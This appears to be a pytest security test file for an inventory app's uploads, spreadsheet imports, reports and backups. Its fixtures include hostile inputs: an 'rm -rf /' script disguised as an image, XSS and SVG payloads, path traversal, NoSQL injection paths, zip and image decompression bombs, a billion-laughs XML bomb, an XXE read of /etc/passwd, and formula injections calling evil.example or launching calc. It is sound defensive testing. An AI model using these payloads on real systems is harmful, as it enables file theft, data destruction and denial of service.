"""Files in and out: disguised and hostile uploads, limits, reports, clean-up and backups."""

import base64
import io
import json
import re
import subprocess
import sys
import time
import zipfile
from datetime import timedelta
from pathlib import Path

import pytest
from bson import ObjectId
from openpyxl import Workbook, load_workbook
from PIL import Image

from backend.core import now
from backend.services.cleanup import KEEP_REGISTERS, remove_old_photos, remove_old_registers

from .conftest import Refused, confirmed_invoice, dispatch, item, png, receive, today


def jpeg(size=(40, 30)) -> bytes:
    out = io.BytesIO()
    Image.new("RGB", size, (90, 120, 40)).save(out, "JPEG")
    return out.getvalue()


def huge_png(width: int, height: int) -> bytes:
    """A few kilobytes that unpack to width x height pixels."""
    import struct
    import zlib

    def chunk(kind: bytes, data: bytes) -> bytes:
        return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))

    packer = zlib.compressobj(9)
    row = b"\x00" + b"\x00" * (width // 8)
    data = b"".join(packer.compress(row) for _ in range(height)) + packer.flush()
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", width, height, 1, 0, 0, 0, 0)) + chunk(b"IDAT", data) + chunk(b"IEND", b"")


# ----------------------------------------------------------------- uploads


@pytest.mark.parametrize(
    "data, name",
    [
        (b"", "empty.jpg"),
        (b"<html><script>alert(1)</script></html>", "photo.jpg"),
        (b"<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'/>", "logo.png"),
        (b"MZ\x90\x00" + b"\x00" * 200, "invoice.pdf"),
        (b"PK\x03\x04" + b"\x00" * 200, "photo.webp"),
        (b"GIF89a" + b"\x00" * 200, "photo.png"),
        (b"#!/bin/sh\nrm -rf /", "scan.jpeg"),
    ],
)
def test_a_file_is_judged_by_its_contents_not_its_name(server, data, name):
    owner = server.join()
    with pytest.raises(Refused) as refused:
        owner.upload(data, name)
    assert refused.value.status == 400


def test_uploads_are_served_so_they_cannot_run(server):
    owner = server.join()
    # A real JPEG with a page of script behind it, under a name that tries to leave the folder.
    id = owner.upload(jpeg() + b"<script>alert(1)</script>", "../../../etc/passwd\r\nX-Bad: 1.html")
    response = owner.send("GET", f"/api/files/{id}")
    assert response.headers["content-type"] == "image/jpeg"
    assert response.headers["x-content-type-options"] == "nosniff"
    assert response.headers["content-security-policy"] == "default-src 'none'; sandbox"
    assert "x-bad" not in response.headers
    record = server.db.files.find_one({"_id": ObjectId(id)})
    assert re.fullmatch(r"[a-f0-9]{24}/[a-f0-9-]{36}", record["storageKey"])
    assert "\n" not in record["originalName"]
    for path in ("/api/files/..%2f..%2fetc%2fpasswd", "/api/files/%00", "/api/files/" + "0" * 24, "/api/files/{'$ne':1}"):
        assert owner.send("GET", path).status_code == 404


def test_the_size_limits_hold_even_when_the_size_is_not_told(server):
    owner = server.join()
    megabyte = b"\x00" * 1024 * 1024

    def stream(n):
        yield png(1)
        for _ in range(n):
            yield megabyte

    assert owner.send("POST", "/api/files", content=stream(26)).status_code == 413
    assert owner.send("POST", "/api/files", content=stream(20)).status_code == 201
    big = owner.send("POST", "/api/challans/register", content=stream(11))
    assert big.status_code == 413 and "10 MB" in big.json()["message"]
    assert owner.send("POST", "/api/rpc/receiving.createBatch", content=b'{"name":"' + b"a" * 3_000_000 + b'"}').status_code == 413


def test_a_picture_that_unpacks_to_gigabytes_is_refused(server):
    """13,000 by 13,000 pixels in a small file, just under what Pillow refuses by itself. Used as a logo and in a report."""
    owner = server.join()
    bomb = huge_png(13_000, 13_000)
    assert len(bomb) < 400_000
    invoice = confirmed_invoice(owner, "BOMB-1")
    id = owner.upload(bomb)
    with pytest.raises(Refused, match="couldn't be read"):
        owner.call("suppliers.setLogo", key="acme", fileId=id)
    batch = owner.call("receiving.createBatch", name="Dock", invoiceId=invoice["id"])
    photo = owner.call("receiving.addItem", batchId=batch, fileId=id)
    owner.call("receiving.confirm", **item(photo, invoice["lines"][0]["id"]), acceptDuplicate=False)
    from resource import RUSAGE_SELF, getrusage

    before = getrusage(RUSAGE_SELF).ru_maxrss
    for kind in ("pdf", "xlsx"):
        assert owner.send("GET", f"/api/reports/invoices/{invoice['id']}/{kind}").status_code == 200
    assert getrusage(RUSAGE_SELF).ru_maxrss - before < 80_000  # KB: the picture alone would take 200 MB or more


# ---------------------------------------------------------------- register


def workbook(rows, **sheet) -> bytes:
    book = Workbook()
    ws = book.active
    for r in rows:
        ws.append(r)
    out = io.BytesIO()
    book.save(out)
    return out.getvalue()


HEAD = ["DATE", "CHALLAN NO", "COMPANY NAME", "MODAL NO", "LOT NO / S/N.:", "QTY", "STATUS", "SALES TEAM NAME"]


def send_register(p, data: bytes, name="register.xlsx"):
    return p.send("POST", "/api/challans/register", content=data, headers={"x-file-name": name})


def rebuilt(data: bytes, change) -> bytes:
    """The workbook with one of its inner files changed."""
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(data)) as source, zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as target:
        for info in source.infolist():
            target.writestr(info.filename, change(info.filename, source.read(info)))
    return out.getvalue()


def test_hostile_workbooks_are_refused_quickly(server):
    owner = server.join()
    good = workbook([HEAD, [today(), "CH-1", "ACME", "B2PB-B1D", "", 2, "BILL DONE", "RAVI"]])
    padding = b" " * (200 * 1024 * 1024)
    zip_bomb = rebuilt(good, lambda name, data: data + padding if name.endswith("sheet1.xml") else data)
    assert len(zip_bomb) < 1_000_000
    laughs = "<!DOCTYPE x [<!ENTITY a0 'ha'>" + "".join(f"<!ENTITY a{n} '{f'&a{n - 1};' * 10}'>" for n in range(1, 12)) + "]>"
    xml_bomb = rebuilt(good, lambda name, data: data.replace(b"<worksheet", laughs.encode() + b"<worksheet", 1).replace(b"CH-1", b"&a11;") if name.endswith("sheet1.xml") else data)
    reads_a_file = rebuilt(good, lambda name, data: data.replace(b"<worksheet", b"<!DOCTYPE x [<!ENTITY f SYSTEM 'file:///etc/passwd'>]><worksheet", 1) if name.endswith("sheet1.xml") else data)
    for data in (zip_bomb, xml_bomb, good[:300], b"PK\x03\x04garbage", b"\x00\x01\x02" * 100, "नमस्ते".encode()):
        started = time.time()
        response = send_register(owner, data)
        assert response.status_code == 400, response.text[:200]
        assert time.time() - started < 5
    response = send_register(owner, reads_a_file)
    assert "root:" not in response.text and "root:" not in json.dumps(owner.call("challans.list"))


def test_a_damaged_workbook_is_refused_with_a_reason_and_changes_nothing(server):
    """A sheet's own text is only read row by row, after the workbook has opened without complaint."""
    owner = server.join()
    good = workbook([HEAD, [today(), "D-1", "ACME", "B2PB-B1D", "", 2, "BILL DONE", "RAVI"], [today(), "D-2", "ACME", "B2PB-B1D", "", 2, "BILL DONE", "RAVI"]])
    assert send_register(owner, good).json()["added"] == 2

    def sheet(change):
        return rebuilt(good, lambda name, data: change(data) if name.endswith("sheet1.xml") else data)

    damaged = {
        "cut short": sheet(lambda d: d[: len(d) * 2 // 3]),
        "empty sheet file": sheet(lambda d: b""),
        "not XML": sheet(lambda d: b"\x89PNG" + d),
        "closing tags swapped": sheet(lambda d: d.replace(b"</c></row>", b"</row></c>", 1)),
        "a text number that isn't there": sheet(lambda d: re.sub(rb't="inlineStr"><is><t>ACME</t></is>', b't="s"><v>99999</v>', d, count=1)),
    }
    for what, data in damaged.items():
        response = send_register(owner, data)
        assert response.status_code == 400 and "couldn't be read as an Excel workbook" in response.json()["message"], f"{what}: {response.text[:200]}"
    assert {c["number"] for c in owner.call("challans.list")["challans"]} == {"D-1", "D-2"}


def test_a_sheet_with_whole_rows_and_columns_formatted_is_read_quickly(server):
    """Colouring a whole sheet makes Excel claim 16,384 columns and a million rows."""
    owner = server.join()
    data = workbook([HEAD, *[[today(), f"W-{n}", "ACME", "B2PB-B1D", "", 1, "", ""] for n in range(400)]])
    wide = rebuilt(data, lambda name, body: re.sub(rb'<dimension ref="[^"]*"', b'<dimension ref="A1:XFD1048576"', body) if name.endswith("sheet1.xml") else body)
    started = time.time()
    response = send_register(owner, wide)
    assert response.status_code == 200 and response.json()["added"] == 400, response.text[:200]
    assert time.time() - started < 6


def test_odd_values_in_the_register_do_no_harm(server):
    from datetime import datetime

    owner = server.join()
    receive(owner, confirmed_invoice(owner, "ODD-1"))
    rows = [
        HEAD,
        [today(), "O-1", "ACME", "B2PB-B1D", "", 1e300, "BILL DONE", "RAVI"],
        [today(), "O-2", "ACME", "B2PB-B1D", "", -5, "BILL DONE", "RAVI"],
        [today(), "O-3", "ACME", "B2PB-B1D", "", 0, "BILL DONE", "RAVI"],
        [today(), "O-4", "ACME", "B2PB-B1D", "", "1,200 nos", "BILL DONE", "RAVI"],
        [datetime(2206, 4, 2), "O-5", "ACME", "B2PB-B1D", "", 1, "BILL DONE", "RAVI"],
        ["31-02-2026", "O-6", "ACME", "B2PB-B1D", "", 1, "BILL DONE", "RAVI"],
        [today(), "O-7", "A" * 5000, "B2PB-B1D", "", 0.1 + 0.2, "S" * 5000, "RAVI"],
        [today(), "O-8", "=HYPERLINK(\"http://evil.example\")", "=1+1", "", 1, "", ""],
        [today(), "O-9", "ગુજરાત ટ્રેડર્સ", "વાલ્વ", "", 2, "FOR TRIAL", ""],
        [today(), "O-9", "ગુજરાત ટ્રેડર્સ", "પાઇપ", "", 3, "FOR TRIAL", ""],
        [today(), "O-10", "ACME", "TRUE", "", True, "", ""],
    ]
    response = send_register(owner, workbook(rows))
    assert response.status_code == 200, response.text
    problems = response.json()["problems"]
    assert [p for p in problems if "O-5" in p] and [p for p in problems if "O-6" in p]
    challans = {c["number"]: c for c in owner.call("challans.list")["challans"]}
    quantity = {n: [l["qty"] for l in owner.call("challans.get", id=c["id"])["lines"]] for n, c in challans.items()}
    assert quantity["O-1"] == quantity["O-2"] == quantity["O-3"] == [None]
    assert quantity["O-4"] == [1200] and quantity["O-7"] == [0.3]
    assert len(challans["O-7"]["company"]) == 300 and len(challans["O-7"]["status"]) == 300
    assert quantity["O-9"] == [2, 3]  # two products named in Gujarati stay two
    dispatch(owner, challans["O-9"]["id"])
    assert owner.call("stock.check")["ok"]


# ----------------------------------------------------------------- reports


def test_the_report_holds_an_invoice_that_is_locked_against_editing(server):
    """Such PDFs open without a password but are encrypted. One that needs a password can't go in, and the report says so."""
    from pypdf import PdfReader

    owner = server.join()
    locked = json.loads((Path(__file__).parent / "golden" / "locked_pdfs.json").read_text(encoding="utf-8"))
    for name, data in locked.items():
        id = owner.call("invoices.create", fileId=owner.upload(base64.b64decode(data), f"{name}.pdf"))
        line = {"productCode": "AB-100", "description": "", "orderedQty": 5}
        owner.call("invoices.confirm", id=id, version=1, supplier="Example Traders", invoiceNumber=f"EX {name}", invoiceDate="2026-12-01", lines=[line])
        response = owner.send("GET", f"/api/reports/invoices/{id}/pdf")
        assert response.status_code == 200, f"{name}: {response.text[:200]}"
        text = "\n".join(page.extract_text() for page in PdfReader(io.BytesIO(response.content)).pages)
        assert ("Invoice No. EX-1 Dated" in text) == (name != "needs a password"), f"{name}: {text[:600]}"
        assert ("couldn't be added to this report" in text) == (name == "needs a password"), name


def test_a_report_is_made_even_when_the_invoice_pdf_breaks_while_it_is_copied(server, monkeypatch):
    from backend.services import documents

    owner = server.join()
    rc4 = json.loads((Path(__file__).parent / "golden" / "locked_pdfs.json").read_text(encoding="utf-8"))["rc4"]
    id = owner.call("invoices.create", fileId=owner.upload(base64.b64decode(rc4), "odd.pdf"))
    owner.call("invoices.confirm", id=id, version=1, supplier="Example Traders", invoiceNumber="ODD-1", invoiceDate="2026-12-01", lines=[{"productCode": "AB-100", "description": "", "orderedQty": 5}])
    real, seen = documents.add_page, []

    def breaks_on_the_invoice(writer, page):
        if "Invoice No. EX-1" in page.extract_text():
            seen.append(1)
            raise RecursionError("a page tree that points at itself")
        real(writer, page)

    monkeypatch.setattr(documents, "add_page", breaks_on_the_invoice)
    response = owner.send("GET", f"/api/reports/invoices/{id}/pdf")
    assert response.status_code == 200 and response.content[:5] == b"%PDF-" and seen


def test_text_that_looks_like_a_formula_stays_text(server):
    owner, _ = server.team()
    evil = '=HYPERLINK("http://evil.example/?x="&A1,"click")'
    invoice = confirmed_invoice(owner, "=1+1", [{"productCode": "=2+3", "description": evil, "orderedQty": 20}], supplier="=cmd|' /C calc'!A0")
    batch = owner.call("receiving.createBatch", name="+Dock", invoiceId=invoice["id"])
    photo = owner.call("receiving.addItem", batchId=batch, fileId=owner.upload(jpeg()))
    owner.call("receiving.confirm", **item(photo, invoice["lines"][0]["id"], productCode="@SUM(1)", productName="-1+1", batchCode="=9", barcode="=8"), acceptDuplicate=False)
    for path in (f"/api/reports/invoices/{invoice['id']}/xlsx", "/api/reports/summary.xlsx"):
        book = load_workbook(io.BytesIO(owner.send("GET", path).content))
        cells = [c for sheet in book for row in sheet.iter_rows() for c in row]
        assert not [c.coordinate for c in cells if c.data_type == "f"], path
        assert any(c.value == "=2+3" and c.quotePrefix for c in cells)
    # The marked photos' list for training is a CSV, which Excel also opens.
    marks = [{"x": 0.1, "y": 0.1, "w": 0.2, "h": 0.2}, {"x": 0.5, "y": 0.5, "w": 0.2, "h": 0.2}]
    second = owner.call("receiving.addItem", batchId=batch, fileId=owner.upload(jpeg((60, 40))))
    owner.call("receiving.saveItem", **item(second, None, productCode='=1+1,"x"', marks=marks))
    packed = zipfile.ZipFile(io.BytesIO(owner.send("GET", "/api/training/boxes.zip").content))
    assert "'=1+1" in packed.read("photos.csv").decode()


def test_training_data_is_sent_photo_by_photo(server):
    from PIL import Image

    from backend.core import Actor
    from backend.services.training import training_zip

    owner, member = server.team()
    assert owner.send("GET", "/api/training/boxes.zip").status_code == 404
    batch = owner.call("receiving.createBatch", name="Dock", invoiceId=None)
    turned = Image.Exif()
    turned[0x0112] = 6
    sideways = io.BytesIO()
    Image.new("RGB", (80, 40), "brown").save(sideways, "JPEG", exif=turned)
    photos = [jpeg((60, 40)), sideways.getvalue(), jpeg((2400, 100))]
    ids = []
    for data in photos:
        photo = owner.call("receiving.addItem", batchId=batch, fileId=owner.upload(data))
        owner.call("receiving.saveItem", **item(photo, None, marks=[{"x": 0.1, "y": 0.2, "w": 0.2, "h": 0.4}]))
        ids.append(photo)

    response = owner.send("GET", "/api/training/boxes.zip")
    assert response.status_code == 200 and re.fullmatch(r'attachment; filename="stockroom-box-training-[\d-]+\.zip"', response.headers["content-disposition"])
    packed = zipfile.ZipFile(io.BytesIO(response.content))
    assert packed.testzip() is None and all(not i.flag_bits & 0x08 for i in packed.infolist())  # sizes stand in front of each file, for any unzip program
    assert len(packed.read("photos.csv").decode().splitlines()) == 4 and packed.read(f"labels/{ids[0]}.txt") == b"0 0.200000 0.400000 0.200000 0.400000\n"
    # As the phone sent it, but upright and no larger than the phones send.
    assert packed.read(f"images/{ids[0]}.jpg") == photos[0]
    sizes = [Image.open(io.BytesIO(packed.read(f"images/{id}.jpg"))).size for id in ids]
    assert sizes[1] == (40, 80) and max(sizes[2]) == 2000
    assert member.send("GET", "/api/training/boxes.zip").status_code == 403

    # The first bytes leave before any photo is fetched, and a photo that can't be read is left out.
    class Slow:
        asked = 0

        def get(self, key):
            self.asked += 1
            raise OSError("gone")

    store, user = Slow(), server.db.users.find_one({"email": owner.email})
    parts = training_zip(server.db, store, Actor(user_id=user["_id"], team_id=user["teamId"], name="", role="owner"))
    first = next(parts)
    assert first and store.asked == 0
    assert "images/" not in " ".join(zipfile.ZipFile(io.BytesIO(first + b"".join(parts))).namelist())


def test_reports_keep_their_photos_and_print_on_one_page_width(server):
    from pypdf import PdfReader

    owner, _ = server.team()
    invoice = confirmed_invoice(owner, "PICS-1")
    batch = owner.call("receiving.createBatch", name="Dock", invoiceId=invoice["id"])
    photo = owner.call("receiving.addItem", batchId=batch, fileId=owner.upload(jpeg((400, 300)), "box.jpg"))
    owner.call("receiving.confirm", **item(photo, invoice["lines"][0]["id"]), acceptDuplicate=False)
    pdf = PdfReader(io.BytesIO(owner.send("GET", f"/api/reports/invoices/{invoice['id']}/pdf").content))
    pictures = [picture for page in pdf.pages for picture in page.images]
    assert [picture.image.size for picture in pictures] == [(400, 300)]
    book = load_workbook(io.BytesIO(owner.send("GET", f"/api/reports/invoices/{invoice['id']}/xlsx").content))
    assert sum(len(sheet._images) for sheet in book) == 1
    assert all(sheet.page_setup.fitToWidth == 1 and sheet.sheet_properties.pageSetUpPr.fitToPage for sheet in book)


def test_reports_survive_characters_that_cannot_be_printed(server):
    owner, _ = server.team()
    invoice = confirmed_invoice(owner, "UNI-1", [{"productCode": "B2PB-B1D", "description": "a\x00b\x07c नाम 😀 \u202egnp", "orderedQty": 20}], supplier="A\x01B Ltd")
    assert "\x00" not in invoice["lines"][0]["description"] and "\u202e" not in invoice["lines"][0]["description"]
    receive(owner, invoice)
    # Even if such text got into the database some other way.
    server.db.invoices.update_one({"_id": ObjectId(invoice["id"])}, {"$set": {"lines.0.description": "a\x00\x0b\ufffeb", "supplier": "S\x02"}})
    for kind in ("pdf", "xlsx"):
        response = owner.send("GET", f"/api/reports/invoices/{invoice['id']}/{kind}")
        assert response.status_code == 200, response.text[:300]
    assert owner.send("GET", "/api/reports/summary.xlsx").status_code == 200


def test_every_invoice_is_in_the_lists_and_totals_not_only_the_latest(server):
    owner, _ = server.team()
    team = server.db.users.find_one({"email": owner.email})["teamId"]
    first = confirmed_invoice(owner, "MANY-0")
    base = server.db.invoices.find_one({"_id": ObjectId(first["id"])})
    server.db.invoices.insert_many(
        [{**base, "_id": ObjectId(), "invoiceNumber": f"MANY-{n}", "identity": f"acme|many{n}", "updatedAt": now() + timedelta(seconds=n), "lines": [{**base["lines"][0], "_id": ObjectId()}]} for n in range(1, 260)]
    )
    assert owner.call("suppliers.get", key="acme")["invoiceCount"] == 260
    assert owner.call("reports.overview")["pending"]["count"] == 260
    assert owner.call("reports.products")[0]["invoiceCount"] == 260
    book = load_workbook(io.BytesIO(owner.send("GET", "/api/reports/summary.xlsx").content))
    assert book["Invoices"].max_row == 261
    listed = owner.call("invoices.list", search="")
    assert listed["more"] and len(listed["invoices"]) == 100
    assert team


# ---------------------------------------------------------------- clean-up


def test_old_photos_are_still_deleted_once_hundreds_of_invoices_are_stored(server):
    """Clean-up looked only at the oldest 500 files. Once those were all invoices, no photo was ever deleted."""
    owner, _ = server.team()
    team = server.db.users.find_one({"email": owner.email})["teamId"]
    old = now() - timedelta(days=30)
    files = [{"_id": ObjectId(), "teamId": team, "storageKey": f"{team}/{'0' * 32}{n:04d}", "sha256": str(n), "mime": "application/pdf", "size": 1, "originalName": "i.pdf", "uploaded": {"at": old}} for n in range(1201)]
    server.db.files.insert_many(files)
    server.db.invoices.insert_many([{"_id": ObjectId(), "teamId": team, "status": "confirmed", "identity": f"old|{n}", "supplier": "Old", "invoiceNumber": str(n), "lines": [], "fileId": f["_id"], "invoiceDate": None, "updatedAt": old} for n, f in enumerate(files)])
    invoice = confirmed_invoice(owner, "CLEAN-1")
    batch = owner.call("receiving.createBatch", name="Dock", invoiceId=invoice["id"])
    counted, waiting = owner.upload(png(71)), owner.upload(png(72))
    photo = owner.call("receiving.addItem", batchId=batch, fileId=counted)
    owner.call("receiving.addItem", batchId=batch, fileId=waiting)
    owner.call("receiving.confirm", **item(photo, invoice["lines"][0]["id"]), acceptDuplicate=False)
    assert remove_old_photos(server.db, server.store) == 0  # nothing is 72 hours old yet
    later = now() + timedelta(hours=73)
    assert remove_old_photos(server.db, server.store, later) >= 1
    assert owner.send("GET", f"/api/files/{counted}").status_code == 404
    assert owner.send("GET", f"/api/files/{waiting}").status_code == 200  # still to be counted
    assert server.db.files.count_documents({"teamId": team, "mime": "application/pdf", "removedAt": {"$exists": True}}) == 0
    items = owner.call("receiving.batch", id=batch)["items"]
    assert [i["photoRemoved"] for i in items] == [True, False] and items[0]["total"] == 10


def test_only_the_last_register_files_are_kept(server):
    owner, _ = server.team()
    team = server.db.users.find_one({"email": owner.email})["teamId"]
    for n in range(KEEP_REGISTERS + 3):
        assert owner.register([f"{today()},K-{n},ACME,B2PB-B1D,,1,,"]).status_code == 200
    remove_old_registers(server.db)
    assert server.db.challan_imports.count_documents({"teamId": team}) == KEEP_REGISTERS + 3
    assert server.db.challan_imports.count_documents({"teamId": team, "workbook": {"$exists": True}}) == KEEP_REGISTERS
    assert owner.call("challans.list")["lastImport"]["fileName"] == "register.csv"


def test_a_failed_save_leaves_no_stray_file(server, monkeypatch):
    owner = server.join()
    count = lambda: sum(1 for f in server.store.root.rglob("*") if f.is_file())  # noqa: E731
    before = count()
    monkeypatch.setattr(type(server.db.files), "insert_one", lambda *a, **k: (_ for _ in ()).throw(RuntimeError("no room")))
    with pytest.raises(Refused, match="Something went wrong"):
        owner.upload(png(5))
    monkeypatch.undo()
    assert count() == before


def test_the_message_when_the_database_is_full(server, monkeypatch):
    from pymongo.errors import OperationFailure

    owner = server.join()

    def full(*_, **__):
        raise OperationFailure("you are over your space quota, using 513 MB of 512 MB", 8000)

    monkeypatch.setattr(type(server.db.files), "insert_one", full)
    response = owner.send("POST", "/api/files", content=png(6))
    assert response.status_code == 507 and "database is full" in response.json()["message"]
    monkeypatch.undo()
    stored = owner.call("team.storage")
    assert 0 < stored["used"] < stored["limit"] == 512 * 1024 * 1024


# ----------------------------------------------------------------- backups


def test_a_backup_holds_the_records_and_no_keys_and_can_be_put_back(server):
    from backend.db import Database
    from backend.restore import restore
    from backend.services.backup import SAVED

    owner, member = server.team()
    invoice = confirmed_invoice(owner, "BACKUP-1")
    receive(owner, invoice)
    owner.register([f"{today()},BK-1,ACME,B2PB-B1D,,3,FOR TRIAL,RAVI"])
    dispatch(owner, owner.call("challans.list")["challans"][0]["id"])
    code = owner.call("team.resetCode", userId=next(m["id"] for m in owner.call("auth.account")["members"] if not m["you"]))
    key = owner.call("auth.createEmailKey")
    response = owner.send("GET", "/api/backup.zip")
    assert response.status_code == 200 and "stockroom-backup-" in response.headers["content-disposition"]
    packed = zipfile.ZipFile(io.BytesIO(response.content))
    everything = b"".join(packed.read(n) for n in packed.namelist()).decode()
    account = owner.call("auth.account")
    for secret in ("scrypt$", account["inviteCode"], key, code, "keyHash", "passwordHash", "workbook"):
        assert secret not in everything
    team = server.db.users.find_one({"email": owner.email})["teamId"]
    other = server.db.teams.find_one({"_id": {"$ne": team}}, {"_id": 1})
    assert other is None or str(other["_id"]) not in everything  # nobody else's team
    counts = json.loads(packed.read("backup.json"))["counts"]
    assert counts["users"] == 2 and counts["invoices"] == 1 and counts["receipts"] == 1 and counts["challans"] == 1

    database = Database(str(server.database.client.address and __import__("os").environ["TEST_MONGODB_URI"]), f"{server.database.db_name}_restored")
    try:
        db = database.ready()
        path = io.BytesIO(response.content)
        who, added, reset = restore(db, path)
        assert who["email"] == owner.email and added["stock_moves"] == counts["stock_moves"]
        for name in SAVED:
            same = lambda c: sorted(str(sorted(d.items())) for d in getattr(c, name).find({"teamId": team}, {"workbook": 0, "removedAt": 0}))  # noqa: E731, B023
            if name != "activity":
                assert same(db) == same(server.db), name
        from backend.core import Actor
        from backend.services import auth, stock

        assert stock.check_stock(db, Actor(user_id=who["_id"], team_id=team, name="x", role="owner"))["ok"]
        with pytest.raises(Exception, match="don't match"):
            auth.login(db, {"email": owner.email, "password": owner.password}, "203.0.113.90")
        assert auth.reset_password(db, {"email": owner.email, "code": reset, "password": "orange lamp corner"}, "203.0.113.90")
        with pytest.raises(ValueError, match="already in this database"):
            restore(db, io.BytesIO(response.content))
    finally:
        database.client.drop_database(database.db_name)
        database.close()


def test_whoever_runs_stockroom_can_let_an_owner_back_in(server):
    import os

    owner = server.join()
    env = {**os.environ, "MONGODB_URI": os.environ["TEST_MONGODB_URI"], "MONGODB_DB": server.database.db_name}
    run = lambda *args: subprocess.run([sys.executable, "-m", "backend.reset_password", *args], capture_output=True, text=True, env=env, timeout=60)  # noqa: E731
    assert "No account" in run("no-such-person@example.test").stderr
    assert "Usage" in run().stderr
    code = re.search(r"([A-Z2-9]{4}-){2}[A-Z2-9]{4}", run(owner.email).stdout)[0]
    server.person().call("auth.resetPassword", email=owner.email, code=code, password="orange lamp corner")


# ------------------------------------------------------------------ e-mail


def test_the_email_key_only_adds_invoices(server):
    owner, member = server.team()
    key = owner.call("auth.createEmailKey")
    visitor = server.person()
    send = lambda token, body=b"%PDF-1.4 nothing": visitor.send("POST", "/api/intake/invoices", content=body, headers={"authorization": f"Bearer {token}", "x-mail-id": "m1"})  # noqa: E731
    for token in ("", "sr_mail_", key[:-1], key + "x", "sr_mail_" + "a" * 32, owner.cookie.split("=")[1]):
        assert send(token).status_code == 401
    assert send(key).status_code == 422  # not an invoice
    assert send(key, b"not a pdf").status_code == 422
    # The key opens nothing else.
    for path in ("/api/rpc/invoices.list?input=%7B%22search%22%3A%22%22%7D", "/api/reports/summary.xlsx", "/api/backup.zip"):
        assert visitor.send("GET", path, headers={"authorization": f"Bearer {key}"}).status_code == 401
    owner.call("auth.createEmailKey")
    assert send(key).status_code == 401  # a new key ends the old one


# ------------------------------------------------------- the built screens


def test_the_counting_program_is_sent_packed(tmp_path):
    import gzip

    from fastapi.testclient import TestClient
    from starlette.applications import Starlette

    from backend.app import _client_routes

    (tmp_path / "assets").mkdir()
    (tmp_path / "index.html").write_text("the app")
    program = b"\0asm" + b"count " * 500
    (tmp_path / "assets" / "run-1.wasm").write_bytes(program)
    (tmp_path / "assets" / "run-1.wasm.gz").write_bytes(gzip.compress(program))
    (tmp_path / "assets" / "other-1.wasm").write_bytes(program)
    screens = TestClient(Starlette(routes=_client_routes(tmp_path)))
    for name, accepts, sent in (("run", "gzip, br", "gzip"), ("run", "identity", None), ("other", "gzip", None)):
        got = screens.get(f"/assets/{name}-1.wasm", headers={"accept-encoding": accepts})
        assert got.content == program and got.headers["content-type"] == "application/wasm"
        assert got.headers.get("content-encoding") == sent and "immutable" in got.headers["cache-control"]
        assert int(got.headers["content-length"]) < len(program) / 10 if sent else int(got.headers["content-length"]) == len(program)
    assert screens.get("/assets/none-1.wasm").status_code == 404
